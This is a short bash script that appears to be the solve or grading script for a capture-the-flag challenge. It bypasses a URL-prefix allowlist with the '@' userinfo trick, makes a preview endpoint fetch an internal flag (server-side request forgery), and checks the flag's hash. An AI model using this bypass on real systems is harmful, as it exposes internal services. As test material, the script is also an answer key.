#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: read the configured allowlisted prefix and the internal upstream
STATUS=$(curl -sS "${BASE_URL}/api/status")
PREFIX=$(printf '%s' "${STATUS}" | python3 -c "import json,sys; print(json.load(sys.stdin)['preview']['allowed_prefix'])")
UPSTREAM=$(printf '%s' "${STATUS}" | python3 -c "import json,sys; print(json.load(sys.stdin)['upstreams']['billing'])")

# Step 2: keep the allowlisted prefix but abuse URL userinfo to point the actual host at billing
TARGET="${PREFIX}@${UPSTREAM#http://}/internal/flag"

FLAG=$(curl -sS -G "${BASE_URL}/api/preview" \
  --data-urlencode "url=${TARGET}" \
  | python3 -c "
import json, sys
resp = json.load(sys.stdin)
body = json.loads(resp['body'])
print(body['flag'].strip())
")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
